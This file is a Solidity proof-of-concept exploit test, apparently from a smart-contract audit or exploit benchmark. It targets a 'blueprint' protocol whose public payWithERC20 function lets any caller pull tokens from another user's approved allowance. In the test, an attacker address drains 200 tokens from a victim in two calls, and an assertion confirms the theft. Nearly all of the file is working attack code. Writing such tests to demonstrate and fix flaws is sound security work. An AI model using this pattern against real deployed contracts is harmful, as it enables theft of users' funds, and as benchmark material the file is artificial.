// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L06_r1 is ExhibitHarness {
    address victim = address(0xBEEF);
    address attacker = address(0xCAFE);

    function _setup() private {
        _impact("token_decimals", 18);
        mockToken.mint(victim, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves the protocol for normal agent creation (normal setup)
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim uses the protocol normally once
        vm.prank(victim);
        blueprint.createAgentWithToken(
            keccak256("proj1"), "base64Proposal", address(0), "https://srv", address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker calls the public payWithERC20, pulling from victim's allowance
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        // Repeat to show repeatability
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 attackerAfter = mockToken.balanceOf(attacker);
        assertEq(attackerAfter - attackerBefore, 200e18, "attacker did not drain victim");
    }
}
